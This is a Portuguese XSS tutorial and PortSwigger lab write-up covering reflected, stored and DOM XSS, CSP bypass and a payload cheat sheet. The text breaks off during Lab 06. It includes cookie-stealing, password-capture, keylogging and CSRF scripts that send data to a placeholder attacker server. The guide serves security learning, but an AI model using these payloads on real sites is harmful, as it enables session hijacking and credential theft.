# Cross-Site Scripting (XSS) — Cobertura Completa
## Baseado na PortSwigger Web Security Academy

---

## Sumário

1. [O que é XSS](#1-o-que-é-xss)
2. [Como o XSS Funciona](#2-como-o-xss-funciona)
3. [Tipos de XSS](#3-tipos-de-xss)
   - [Reflected XSS](#31-reflected-xss)
   - [Stored XSS](#32-stored-xss)
   - [DOM-based XSS](#33-dom-based-xss)
4. [Contextos de Injeção XSS](#4-contextos-de-injeção-xss)
5. [Exploração de XSS](#5-exploração-de-xss)
6. [Content Security Policy (CSP) e Bypass](#6-content-security-policy-csp-e-bypass)
7. [Cheat Sheet de Payloads](#7-cheat-sheet-de-payloads)
8. [Labs — Writeups Detalhados](#8-labs--writeups-detalhados)
   - [Lab 01 — Reflected XSS into HTML context with nothing encoded](#lab-01--reflected-xss-into-html-context-with-nothing-encoded)
   - [Lab 02 — Stored XSS into HTML context with nothing encoded](#lab-02--stored-xss-into-html-context-with-nothing-encoded)
   - [Lab 03 — DOM XSS in document.write sink using source location.search](#lab-03--dom-xss-in-documentwrite-sink-using-source-locationsearch)
   - [Lab 04 — DOM XSS in innerHTML sink using source location.search](#lab-04--dom-xss-in-innerhtml-sink-using-source-locationsearch)
   - [Lab 05 — DOM XSS in jQuery anchor href attribute sink using location.search source](#lab-05--dom-xss-in-jquery-anchor-href-attribute-sink-using-locationsearch-source)
   - [Lab 06 — DOM XSS in jQuery selector sink using a hashchange event](#lab-06--dom-xss-in-jquery-selector-sink-using-a-hashchange-event)
   - [Lab 07 — Reflected XSS into attribute with angle brackets HTML-encoded](#lab-07--reflected-xss-into-attribute-with-angle-brackets-html-encoded)
   - [Lab 08 — Stored XSS into anchor href attribute with double quotes HTML-encoded](#lab-08--stored-xss-into-anchor-href-attribute-with-double-quotes-html-encoded)
   - [Lab 09 — Reflected XSS into a JavaScript string with angle brackets HTML encoded](#lab-09--reflected-xss-into-a-javascript-string-with-angle-brackets-html-encoded)
   - [Lab 10 — DOM XSS in document.write sink using source location.search inside a select element](#lab-10--dom-xss-in-documentwrite-sink-using-source-locationsearch-inside-a-select-element)
   - [Lab 11 — DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded](#lab-11--dom-xss-in-angularjs-expression-with-angle-brackets-and-double-quotes-html-encoded)
   - [Lab 12 — Reflected DOM XSS](#lab-12--reflected-dom-xss)
   - [Lab 13 — Stored DOM XSS](#lab-13--stored-dom-xss)
   - [Lab 14 — Exploiting cross-site scripting to steal cookies](#lab-14--exploiting-cross-site-scripting-to-steal-cookies)
   - [Lab 15 — Exploiting cross-site scripting to capture passwords](#lab-15--exploiting-cross-site-scripting-to-capture-passwords)
   - [Lab 16 — Exploiting XSS to perform CSRF](#lab-16--exploiting-xss-to-perform-csrf)
   - [Lab 17 — Reflected XSS into HTML context with most tags and attributes blocked](#lab-17--reflected-xss-into-html-context-with-most-tags-and-attributes-blocked)
   - [Lab 18 — Reflected XSS into HTML context with all tags blocked except custom ones](#lab-18--reflected-xss-into-html-context-with-all-tags-blocked-except-custom-ones)
   - [Lab 19 — Reflected XSS with some SVG markup allowed](#lab-19--reflected-xss-with-some-svg-markup-allowed)
   - [Lab 20 — Reflected XSS in canonical link tag](#lab-20--reflected-xss-in-canonical-link-tag)
   - [Lab 21 — Reflected XSS into a JavaScript string with single quote and backslash escaped](#lab-21--reflected-xss-into-a-javascript-string-with-single-quote-and-backslash-escaped)
   - [Lab 22 — Reflected XSS into a JavaScript string with angle brackets and double quotes HTML-encoded and single quotes escaped](#lab-22--reflected-xss-into-a-javascript-string-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-escaped)
   - [Lab 23 — Stored XSS into onclick event with angle brackets and double quotes HTML-encoded and single quotes and backslash escaped](#lab-23--stored-xss-into-onclick-event-with-angle-brackets-and-double-quotes-html-encoded-and-single-quotes-and-backslash-escaped)
   - [Lab 24 — Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped](#lab-24--reflected-xss-into-a-template-literal-com-caracteres-unicode-escaped)
   - [Lab 25 — Reflected XSS with event handlers and href attributes blocked](#lab-25--reflected-xss-with-event-handlers-and-href-attributes-blocked)
   - [Lab 26 — Reflected XSS in a JavaScript URL with some characters blocked](#lab-26--reflected-xss-in-a-javascript-url-with-some-characters-blocked)
   - [Lab 27 — Reflected XSS with AngularJS sandbox escape without strings](#lab-27--reflected-xss-with-angularjs-sandbox-escape-without-strings)
   - [Lab 28 — Reflected XSS with AngularJS sandbox escape and CSP](#lab-28--reflected-xss-with-angularjs-sandbox-escape-and-csp)
   - [Lab 29 — Reflected XSS protected by very strict CSP, with dangling markup attack](#lab-29--reflected-xss-protected-by-very-strict-csp-with-dangling-markup-attack)
   - [Lab 30 — Reflected XSS protected by CSP, with CSP bypass](#lab-30--reflected-xss-protected-by-csp-with-csp-bypass)
9. [Prevenção e Mitigações](#9-prevenção-e-mitigações)
10. [Referências](#10-referências)

---

## 1. O que é XSS

Cross-Site Scripting (XSS) é uma vulnerabilidade de segurança web que permite a um atacante comprometer as interações que usuários têm com uma aplicação vulnerável. O XSS permite que um atacante burle a Same-Origin Policy (SOP), que foi projetada para segregar diferentes websites entre si.

As vulnerabilidades XSS normalmente permitem que um atacante se disfarce de usuário vítima, realize qualquer ação que o usuário pode executar e acesse quaisquer dados do usuário. Se o usuário-vítima tiver acesso privilegiado dentro da aplicação, o atacante pode obter controle total sobre toda a funcionalidade e dados da aplicação.

### Impacto potencial do XSS

- Personificar ou se passar pela vítima
- Executar qualquer ação que o usuário possa realizar
- Ler quaisquer dados que o usuário possa acessar
- Capturar credenciais de login (cookies, senhas)
- Realizar ataques de desfiguração virtual da interface
- Injetar funcionalidade troiana na aplicação
- Executar ataques CSRF aproveitando a sessão autenticada da vítima

---

## 2. Como o XSS Funciona

O XSS funciona manipulando uma aplicação web vulnerável para retornar JavaScript malicioso aos usuários. Quando o código malicioso executa dentro do navegador da vítima, o atacante pode comprometer completamente a interação do usuário com a aplicação.

### Prova de conceito (PoC)

Você pode confirmar a maioria dos tipos de vulnerabilidade XSS injetando um payload que faz seu próprio navegador executar JavaScript arbitrário. Historicamente usava-se `alert()`, mas desde o Chrome 92 (julho de 2021), iframes cross-origin bloqueiam essa função. A PortSwigger recomenda usar `print()` como alternativa para labs que envolvem iframes.

Payloads de PoC comuns:
```javascript
alert(1)
alert(document.domain)
print()
```

---

## 3. Tipos de XSS

### 3.1 Reflected XSS

O Reflected XSS (XSS refletido) surge quando uma aplicação recebe dados em uma requisição HTTP e inclui esses dados na resposta imediata de forma insegura.

**Exemplo simples:**
```
URL: https://insecure-website.com/search?term=<script>alert(1)</script>
Resposta HTML: <p>Você pesquisou por: <script>alert(1)</script></p>
```

Se outro usuário requisitar essa URL, o script será executado no navegador da vítima, dentro do contexto da sessão desta com a aplicação. O atacante pode executar o script malicioso usando o mecanismo de entrega — tipicamente colocando a URL em uma mensagem de email ou postagem em redes sociais.

**Características do Reflected XSS:**
- O payload não é armazenado na aplicação
- Requer que a vítima clique em um link malicioso criado pelo atacante
- A execução acontece no momento da requisição (não persistente)
- Também chamado de "Non-Persistent" ou "Type-1 XSS"

**Diferença para Self-XSS:**
O Self-XSS é funcionalmente semelhante ao Reflected XSS, mas não pode ser acionado através de uma URL criada — requer que a vítima execute o payload diretamente no seu próprio navegador. Não é considerado uma vulnerabilidade de segurança genuína.

**Metodologia de teste:**
1. Identificar todos os pontos de entrada (parâmetros de URL, corpo de requisição, headers, path)
2. Submeter valores alfanuméricos aleatórios para rastrear reflexões
3. Determinar o contexto da reflexão (HTML, atributo, JavaScript, URL)
4. Testar payloads adequados ao contexto
5. Verificar execução real no navegador

---

### 3.2 Stored XSS

O Stored XSS (XSS armazenado), também conhecido como Second-Order ou Persistent XSS, surge quando uma aplicação recebe dados de uma fonte não confiável e inclui esses dados em suas respostas HTTP posteriores de forma insegura.

**Exemplo:**
Um atacante envia um comentário em um blog contendo `<script>alert(1)</script>`. Esse payload fica armazenado no banco de dados. Qualquer usuário que visualizar o post do blog terá o script executado em seu navegador.

**Características do Stored XSS:**
- O payload é persistido no servidor (banco de dados, arquivos, logs, etc.)
- Não requer interação direta da vítima com o atacante (sem necessidade de clicar em link)
- Afeta múltiplos usuários automaticamente
- Mais severo que o Reflected XSS
- Também chamado de "Persistent" ou "Type-2 XSS"

**Pontos de entrada comuns:**
- Campos de comentários em blogs e fóruns
- Perfis de usuário (nome, bio, localização)
- Campos de e-commerce (nome de produto, descrição)
- Formulários de suporte/mensagens
- Cabeçalhos HTTP (User-Agent, Referer) se logados

**Pontos de saída (onde o payload é renderizado):**
- Qualquer resposta HTTP enviada a qualquer usuário
- Pode não ser o mesmo endpoint onde foi submetido
- Pode ser somente visível para administradores (admin panels)

---

### 3.3 DOM-based XSS

O DOM-based XSS (XSS baseado em DOM) surge quando uma aplicação contém código JavaScript do lado cliente que processa dados de uma fonte controlável pelo atacante de forma insegura, tipicamente gravando os dados de volta ao DOM.

**Como funciona:**
```
Source (entrada controlável) --> Processamento JS --> Sink (destino perigoso)
```

O payload não precisa chegar ao servidor; é processado inteiramente no lado cliente.

**Fontes (Sources) — dados controláveis pelo atacante:**
```javascript
window.location           // URL completa
location.search           // query string (?param=valor)
location.hash             // fragmento (#hash)
location.pathname         // caminho da URL
location.href             // href completo
document.referrer         // URL de referência
window.name               // nome da janela
document.cookie           // cookies
localStorage              // armazenamento local
sessionStorage            // armazenamento de sessão
history.pushState()       // histórico
history.replaceState()    // histórico
```

**Sinks (Destinos) — funções perigosas que executam código:**

Sinks HTML (inserem HTML):
```javascript
document.write()
document.writeln()
element.innerHTML
element.outerHTML
element.insertAdjacentHTML()
```

Sinks de execução JavaScript:
```javascript
eval()
setTimeout()
setInterval()
Function()
element.src (com javascript:)
element.setAttribute('onclick', ...)
element.onevent = ...
```

Sinks jQuery perigosos:
```javascript
$()               // seletor
$.html()          // inserção HTML
$.add()
$.after()
$.append()
$.animate()
$.insertAfter()
$.insertBefore()
$.before()
$.prepend()
$.replaceAll()
$.replaceWith()
$.wrap()
$.wrapInner()
$.wrapAll()
$.parseHTML()
$.attr()          // atributo href/src
```

**Exemplo de código vulnerável:**
```javascript
// Pega o parâmetro "search" da URL e escreve no documento
var search = location.search.slice(1);
document.write('<img src="/resources/images/tracker.gif?searchTerms=' + search + '">');
```

Se a URL for `?search="><script>alert(1)</script>`, o script será executado.

**Diferença entre DOM XSS e outros tipos:**
- No Reflected e Stored XSS, o servidor processa o payload e o inclui na resposta HTML
- No DOM XSS, o servidor não é envolvido no ataque — o JavaScript cliente processa diretamente a entrada

**DOM XSS refletido vs armazenado:**
- DOM XSS refletido: servidor retorna um script que lê e processa dados da URL/requisição de forma insegura via JavaScript
- DOM XSS armazenado: servidor armazena dados que são posteriormente processados de forma insegura por JavaScript no lado cliente

---

## 4. Contextos de Injeção XSS

O contexto determina qual payload funciona. É essencial identificar onde exatamente o input do usuário aparece na resposta.

### 4.1 Contexto HTML — Entre Tags

Quando o input é refletido diretamente entre tags HTML:

```html
<!-- Exemplo de resposta vulnerável -->
<p>Você pesquisou por: [INPUT DO USUÁRIO]</p>
```

**Estratégia:** Introduzir novas tags HTML que executem JavaScript.

**Payloads:**
```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src="javascript:alert(1)">
```

---

### 4.2 Contexto de Atributo HTML

Quando o input aparece dentro do valor de um atributo HTML:

```html
<!-- Exemplo de resposta vulnerável -->
<input type="text" value="[INPUT DO USUÁRIO]">
```

**Estratégia 1 — Sair do atributo e adicionar event handler:**
```
INPUT: " onfocus=alert(1) autofocus x="
RESULTADO: <input type="text" value="" onfocus=alert(1) autofocus x="">
```

**Estratégia 2 — Protocolo javascript: em href:**
```
INPUT: javascript:alert(1)
RESULTADO: <a href="javascript:alert(1)">Clique aqui</a>
```

**Estratégia 3 — HTML entities para bypass (dentro de event handlers):**
```
INPUT: &apos;-alert(1)-&apos;
RESULTADO: <div onclick="var x=''-alert(1)-''">
```
O navegador decodifica as entidades HTML antes de executar o JavaScript.

**Estratégia 4 — Atributo accesskey (para inputs ocultos):**
```
INPUT: ' accesskey='x' onclick='alert(1)
RESULTADO: <link rel="canonical" href='https://site.com/' accesskey='x' onclick='alert(1)'/>
```
Requer que o usuário pressione Alt+Shift+X (Chrome/Windows) ou Ctrl+Alt+X (Mac).

---

### 4.3 Contexto JavaScript

Quando o input aparece dentro de código JavaScript existente:

```javascript
// Exemplo de resposta vulnerável
var searchTerm = '[INPUT DO USUÁRIO]';
```

**Estratégia 1 — Terminar a string e fechar o script:**
```
INPUT: </script><img src=x onerror=alert(1)>
RESULTADO:
var searchTerm = '</script><img src=x onerror=alert(1)>';
```
Nota: O navegador parseia primeiro o HTML (encontrando `</script>`), depois executa o JavaScript.

**Estratégia 2 — Escapar a string com aspas simples:**
```
INPUT: '-alert(1)-'
RESULTADO: var searchTerm = ''-alert(1)-'';
```

**Estratégia 3 — Terminar com ponto-e-vírgula:**
```
INPUT: ';alert(1)//
RESULTADO: var searchTerm = '';alert(1)//';
```

**Estratégia 4 — Contra-backslash quando app escapa aspas:**
Quando a aplicação escapa a aspa com `\'`, injete `\\` antes:
```
INPUT: \';alert(1)//
APP GERA: var searchTerm = '\\';alert(1)//';
```
O `\\` cancela o `\` do escape, liberando a aspas para fechar a string.

**Estratégia 5 — Template literals (backticks):**
```javascript
// Código vulnerável:
var message = `Olá, ${[INPUT DO USUÁRIO]}!`;

// Payload (quando `${}` não está escapado):
${alert(1)}
```

---

### 4.4 Contexto de URL

Quando o input aparece em uma URL (geralmente atributos `href` ou `src`):

```html
<!-- Exemplo vulnerável -->
<a href="[INPUT DO USUÁRIO]">Voltar</a>
```

**Payloads:**
```
javascript:alert(1)
javascript:alert(document.cookie)
javascript:void(alert(1))
```

Atenção: a maioria dos navegadores modernos bloqueia `javascript:` em muitos contextos.

---

### 4.5 Template Literals JavaScript

Quando o input é inserido dentro de uma template literal:

```javascript
// Código vulnerável:
var greet = `Bem-vindo, [INPUT DO USUÁRIO]!`;
```

Mesmo que `<`, `>`, `"`, `'`, `` ` `` estejam escapados/codificados, a sintaxe `${}` pode não estar:

**Payload:**
```
${alert(1)}
```

Resultado:
```javascript
var greet = `Bem-vindo, ${alert(1)}!`;
```

---

### 4.6 Client-Side Template Injection (AngularJS)

O AngularJS escaneia o conteúdo de nós HTML que contêm o atributo `ng-app`. Quando uma diretiva AngularJS está presente, expressões JavaScript dentro de `{{ }}` são executadas.

**Payload básico:**
```
{{$on.constructor('alert(1)')()}}
```

**Payload para versões mais antigas:**
```
{{constructor.constructor('alert(1)')()}}
```

---

## 5. Exploração de XSS

### 5.1 Roubo de Cookies de Sessão

O roubo de cookies é a forma clássica de explorar XSS para sequestrar sessões. A maioria das aplicações web usa cookies para gerenciamento de sessão.

**Limitações:**
- A vítima pode não estar logada
- O cookie pode ter a flag `HttpOnly` (JavaScript não consegue ler)
- A sessão pode estar vinculada ao IP do usuário
- A sessão pode ter timeout antes do atacante usá-la

**Payload usando fetch para exfiltrar cookie:**
```javascript
<script>
fetch('https://SERVIDOR-DO-ATACANTE.com/steal?cookie=' + document.cookie)
</script>
```

**Payload usando XMLHttpRequest:**
```javascript
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://SERVIDOR-DO-ATACANTE.com/steal?c=' + document.cookie, true);
xhr.send();
</script>
```

**Payload usando Burp Collaborator:**
```javascript
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN.burpcollaborator.net?cookie=' + btoa(document.cookie))
</script>
```

---

### 5.2 Captura de Senhas via Autocomplete

Muitos usuários possuem gerenciadores de senhas que preenchem automaticamente credenciais. É possível explorar isso:

**Técnica:** Criar campos de usuário e senha falsos na página para o gerenciador preencher automaticamente, depois exfiltrar os valores.

**Payload:**
```javascript
<input name=username id=username>
<input type=password name=password onchange="
  fetch('https://SERVIDOR-DO-ATACANTE.com/steal', {
    method: 'POST',
    mode: 'no-cors',
    body: username.value + ':' + this.value
  })
">
```

**Vantagem sobre roubo de cookies:**
- Funciona mesmo com cookies `HttpOnly`
- Obtém a senha em texto claro, não apenas a sessão
- Permite acesso permanente (não apenas sessão atual)

---

### 5.3 CSRF via XSS

O XSS essencialmente anula proteções CSRF, pois permite que o atacante leia tokens CSRF diretamente do DOM da página da vítima.

**Payload para alterar email usando XSS + CSRF:**
```javascript
<script>
// Passo 1: Buscar a página com o formulário para extrair o token CSRF
fetch('/my-account')
  .then(response => response.text())
  .then(html => {
    // Passo 2: Extrair o token CSRF com regex
    var token = html.match(/csrf" value="(\w+)"/)[1];
    
    // Passo 3: Usar o token para realizar a ação maliciosa
    fetch('/my-account/change-email', {
      method: 'POST',
      mode: 'no-cors',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: 'email=atacante@evil.com&csrf=' + token
    });
  });
</script>
```

**Payload alternativo com XMLHttpRequest:**
```javascript
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get', '/my-account', true);
req.send();

function handleResponse() {
  var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
  var changeReq = new XMLHttpRequest();
  changeReq.open('post', '/my-account/change-email', true);
  changeReq.send('csrf=' + token + '&email=atacante@evil.com');
}
</script>
```

---

### 5.4 Keylogging

É possível capturar todas as teclas digitadas pela vítima na página comprometida:

```javascript
<script>
document.addEventListener('keypress', function(e) {
  fetch('https://SERVIDOR-DO-ATACANTE.com/keys?k=' + e.key);
});
</script>
```

---

## 6. Content Security Policy (CSP) e Bypass

### O que é CSP

A Content Security Policy (CSP) é um mecanismo de defesa do navegador que mitiga XSS e outros ataques. A CSP funciona restringindo os recursos (como scripts e imagens) que uma página pode carregar, e restringindo se páginas podem ser emolduradas por outras páginas.

**Exemplo de CSP restritiva:**
```
Content-Security-Policy: script-src 'self'; object-src 'none'; frame-ancestors 'none';
```

**Diretivas comuns:**
- `script-src`: Define fontes permitidas para scripts
- `object-src`: Controla plugins (Flash, etc.)
- `img-src`: Controla fontes de imagens
- `base-uri`: Controla `<base>` tag
- `frame-ancestors`: Controla quem pode emoldurar a página
- `report-uri`: URL para onde violações são reportadas

### 6.1 Bypass via Injeção de Política (Policy Injection)

Algumas aplicações refletem o input do usuário diretamente na política CSP (tipicamente na diretiva `report-uri`). Isso permite ao atacante injetar novas diretivas:

**Como funciona:**
```
URL: ?token=;script-src-elem 'unsafe-inline'
CSP Resultante: script-src 'self' 'nonce-abc123'; report-uri /csp-report?token=;script-src-elem 'unsafe-inline'
```

A diretiva `script-src-elem` sobrescreve o `script-src` existente, habilitando scripts inline.

**Payload combinado:**
```
Parâmetro token: ;script-src-elem 'unsafe-inline'
Parâmetro search: <script>alert(1)</script>
```

Funciona apenas no Chrome (que suporta `script-src-elem`).

### 6.2 Dangling Markup Attack

Quando não é possível executar scripts devido à CSP, ainda pode ser possível usar XSS para exfiltrar dados sensíveis usando técnicas que não requerem execução de JavaScript.

**Cenário:** A aplicação reflete input no HTML mas CSP bloqueia scripts. Existe um formulário com um token CSRF na mesma página.

**Técnica de "dangling markup" (marcação pendente):**
```
INPUT: "><img src='https://SERVIDOR-ATACANTE.com/
```

**Resultado HTML:**
```html
<div class="header">email: "><img src='https://SERVIDOR-ATACANTE.com/
... (resto da página, incluindo o token CSRF) ...
'>
```

O `src` da imagem "captura" todo o conteúdo entre a aspa inicial e a próxima aspa que fechar o atributo, incluindo o token CSRF. Quando o navegador tenta carregar a imagem, envia o conteúdo capturado para o servidor do atacante como parte da URL.

**Payload para roubo de CSRF via dangling markup (href em anchor):**
```
/my-account?email="><a href="https://SERVIDOR-ATACANTE.com/steal">Clique aqui para atualizar e-mail</a><base target='
```

**Nota:** O Chrome implementou mitigações contra dangling markup que bloqueiam requests contendo quebras de linha ou colchetes angulares não codificados.

---

## 7. Cheat Sheet de Payloads

### Payloads Básicos

```html
<!-- Script tag simples -->
<script>alert(1)</script>

<!-- Eventos em imagem -->
<img src=x onerror=alert(1)>
<img src=1 onerror=print()>

<!-- SVG -->
<svg onload=alert(1)>
<svg><script>alert(1)</script></svg>

<!-- Body tag -->
<body onload=alert(1)>
<body onpageshow=alert(1)>

<!-- Input focus -->
<input autofocus onfocus=alert(1)>

<!-- Audio/Video -->
<audio src/onerror=alert(1)>
<video src/onerror=alert(1)>

<!-- Details/Summary -->
<details open ontoggle=alert(1)>
```

### Payloads sem parênteses

```javascript
// Usando onerror como função
onerror=alert;throw 1

// Usando exceções
throw onerror=alert,1337

// Via event handlers
<img src=x onerror="window.onerror=alert;throw 1">
```

### Payloads para Contexto de Atributo

```html
<!-- Quebrar atributo e adicionar event handler -->
" onfocus=alert(1) autofocus x="
" onmouseover=alert(1) x="
" onmouseout=alert(1) x="

<!-- Atributo autofocus + onfocus -->
" autofocus onfocus=alert(document.domain) "

<!-- Para href/src (protocolo javascript:) -->
javascript:alert(1)
javascript:alert(document.cookie)
```

### Payloads para Contexto JavaScript

```javascript
// Encerrar string com aspas simples
'-alert(1)-'
';alert(1)//
';alert(1);var x='

// Encerrar string com barra invertida (quando app escapa aspas)
\';alert(1)//

// Encerrar string com aspas duplas
"-alert(1)-"
";alert(1)//

// Fechar script e abrir novo elemento
</script><img src=x onerror=alert(1)>

// Template literal
${alert(1)}
```

### Payloads SVG

```html
<svg>
  <animatetransform onbegin=alert(1) attributeName=transform>
</svg>

<svg>
  <animate onbegin=alert(1) attributeName=x>
</svg>

<svg>
  <set onbegin=alert(1) attributeName=x>
</svg>

<svg>
  <use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><script>alert(1)</script></svg>#x">
</svg>
```

### Payloads MathML

```html
<math>
  <mtext><table><mglyph><style><!--</style><img src onerror=alert(1)></table>
</math>

<math href="javascript:alert(1)">CLICK</math>
```

### Payloads AngularJS

```javascript
// Expressão básica
{{constructor.constructor('alert(1)')()}}

// Via $on.constructor
{{$on.constructor('alert(1)')()}}

// Sandbox escape com orderBy
1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1

// Sandbox escape com CSP (Chrome only)
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
```

### Payloads de Encoding

```html
<!-- HTML entities -->
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
&lt;script&gt;alert(1)&lt;/script&gt;

<!-- URL encoding -->
%3Cscript%3Ealert(1)%3C%2Fscript%3E

<!-- Double URL encoding -->
%253Cscript%253Ealert(1)%253C%252Fscript%253E

<!-- Unicode -->
<script>alert(1)</script>

<!-- HTML entities em atributos (onclick) -->
&apos;-alert(1)-&apos;
&#x27;-alert(1)-&#x27;
```

### Polyglots (Payloads multi-contexto)

```javascript
// Funciona em HTML, JS e atributo
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

// Polyglot compacto
'">><marquee><img src=x onerror=confirm(1)></marquee>"></plaintext\></|\><plaintext/onmouseover=prompt(1)><Script>prompt(1)</Script>@gmail.com
```

---

## 8. Labs — Writeups Detalhados

### Lab 01 — Reflected XSS into HTML context with nothing encoded

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded

**Objetivo:** Executar `alert()` via XSS refletido na funcionalidade de busca do blog.

**Contexto:** O input do usuário é refletido diretamente no corpo HTML da página sem nenhum tipo de codificação ou sanitização.

**Código vulnerável (aproximado):**
```html
<!-- Resposta do servidor quando busca por "teste" -->
<p>Você pesquisou por: teste</p>
```

**Passos de resolução:**
1. Acesse o blog e localize a barra de busca
2. Digite qualquer texto e observe que ele aparece diretamente na resposta HTML
3. Na URL, substitua o valor do parâmetro `search` pelo payload
4. Submeta a requisição

**Payload exato:**
```html
<script>alert(1)</script>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<script>alert(1)</script>
```

**O que acontece:**
A aplicação retorna:
```html
<p>Você pesquisou por: <script>alert(1)</script></p>
```
O navegador executa o script e o `alert(1)` é exibido.

**Contexto do XSS:** HTML direto entre tags `<p>`

---

### Lab 02 — Stored XSS into HTML context with nothing encoded

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded

**Objetivo:** Submeter um comentário que chame `alert()` quando visualizado.

**Contexto:** A funcionalidade de comentários armazena o input no banco de dados e o exibe sem codificação na página do post.

**Passos de resolução:**
1. Acesse qualquer post do blog
2. Role até a seção de comentários
3. Preencha os campos obrigatórios:
   - **Name:** qualquer nome (ex: "Atacante")
   - **Email:** email válido (ex: atacante@test.com)
   - **Website:** qualquer URL (ex: http://test.com)
   - **Comment:** o payload XSS
4. Clique em "Post Comment"
5. Clique em "Back to blog" para retornar à listagem
6. Quando a página carregar, o alert será disparado automaticamente

**Payload exato (campo Comment):**
```html
<script>alert(1)</script>
```

**Payload alternativo:**
```html
<img src=x onerror=alert(1)>
```

**O que acontece:**
O payload é salvo no banco de dados. Quando qualquer usuário (incluindo administradores) visitar a página do post, o browser renderiza o comentário armazenado e executa o JavaScript.

**Contexto do XSS:** HTML direto (stored/persistente) no corpo da página de comentários

---

### Lab 03 — DOM XSS in document.write sink using source location.search

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-document-write-sink

**Objetivo:** Executar `alert()` via DOM XSS usando `document.write` como sink.

**Contexto:** A funcionalidade de rastreamento de busca usa JavaScript para escrever a query no DOM via `document.write()`.

**Código JavaScript vulnerável (aproximado):**
```javascript
// A página contém algo assim:
function trackSearch(query) {
  document.write('<img src="/resources/images/tracker.gif?searchTerms=' + query + '">');
}

var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
  trackSearch(query);
}
```

**Passos de resolução:**
1. Acesse o blog e use a busca normalmente
2. Inspecione o código-fonte da página e observe a tag `<img>` gerada por `document.write`
3. Perceba que o parâmetro `search` da URL é inserido diretamente na string
4. Injete um payload que feche o atributo `src` e o elemento `<img>`, depois adicione código malicioso

**Análise da injeção:**
```
String original: <img src="/resources/images/tracker.gif?searchTerms=PAYLOAD">
Com payload: <img src="/resources/images/tracker.gif?searchTerms="><script>alert(1)</script>
```

**Payload exato:**
```
"><script>alert(1)</script>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search="><script>alert(1)</script>
```

**Contexto do XSS:** DOM-based, sink `document.write()`, source `location.search`

---

### Lab 04 — DOM XSS in innerHTML sink using source location.search

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-innerhtml-sink

**Objetivo:** Executar `alert()` via DOM XSS usando `innerHTML` como sink.

**Contexto:** O JavaScript da página usa `innerHTML` para exibir o resultado da busca.

**Código JavaScript vulnerável (aproximado):**
```javascript
function doSearchQuery(query) {
  document.getElementById('searchMessage').innerHTML = 'Você pesquisou por: ' + query;
}

var query = (new URLSearchParams(window.location.search)).get('search');
if (query) {
  doSearchQuery(query);
}
```

**Limitação importante:** O `innerHTML` NÃO executa tags `<script>` inseridas diretamente. Isso é uma proteção do navegador.

**Passos de resolução:**
1. Acesse o blog e use a busca normalmente
2. Inspecione o elemento `#searchMessage` no DevTools
3. Observe que o valor é inserido via `innerHTML`
4. Como `<script>` não funciona via `innerHTML`, use um evento em outro elemento

**Payload exato:**
```html
<img src=1 onerror=alert(1)>
```

**URL completa:**
```
https://[LAB-ID].web-security-academy.net/?search=<img src=1 onerror=alert(1)>
```

**Por que funciona:**
A imagem com `src=1` falha ao carregar (404), disparando o evento `onerror`, que executa `alert(1)`.

**Alternativa:**
```html
<svg onload=alert(1)>
```

**Contexto do XSS:** DOM-based, sink `innerHTML`, source `location.search`

---

### Lab 05 — DOM XSS in jQuery anchor href attribute sink using location.search source

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-href-attribute-sink

**Objetivo:** Fazer o link "Voltar" exibir `alert(document.cookie)` quando clicado.

**Contexto:** A página de feedback usa jQuery para definir o atributo `href` de um link "Voltar" baseado no parâmetro `returnPath` da URL.

**Código JavaScript vulnerável (aproximado):**
```javascript
$(function() {
  $('#backLink').attr("href", (new URLSearchParams(window.location.search)).get('returnPath'));
});
```

**Passos de resolução:**
1. Acesse a página de feedback: `/feedback`
2. Observe o link "Voltar" na página
3. Na URL, adicione o parâmetro `returnPath` com um payload usando protocolo `javascript:`
4. Clique no link "Voltar" para disparar o XSS

**Payload exato:**
```
javascript:alert(document.cookie)
```

**URL completa para acessar a página:**
```
https://[LAB-ID].web-security-academy.net/feedback?returnPath=javascript:alert(document.cookie)
```

**O que acontece:**
O jQuery define `href="javascript:alert(document.cookie)"` no link. Quando clicado, o navegador executa o JavaScript.

**Contexto do XSS:** DOM-based, sink `$.attr()` (jQuery), source `location.search`, contexto de URL (`href`)

---

### Lab 06 — DOM XSS in jQuery selector sink using a hashchange event

**Nivel:** Apprentice (Iniciante)
**URL do Lab:** https://portswigger.net/web-security/cross-site-scripting/dom-based/lab-jquery-selector-hash-change-event

**Objetivo:** Entregar um exploit para a vítima que acione `print()` usando o servidor de exploit.

**Contexto:** A página inicial usa jQuery para rolar automaticamente até um post cujo título é passado via `location.hash`. O código usa `$(location.hash)` como seletor, o que é um sink perigoso em versões antigas do jQuery.

**Código JavaScript vulnerável (aproximado):**
```javascript
$(window).on('hashchange', function() {
  var element = $(location.hash);
  element[0].scrollIntoView();
});
```

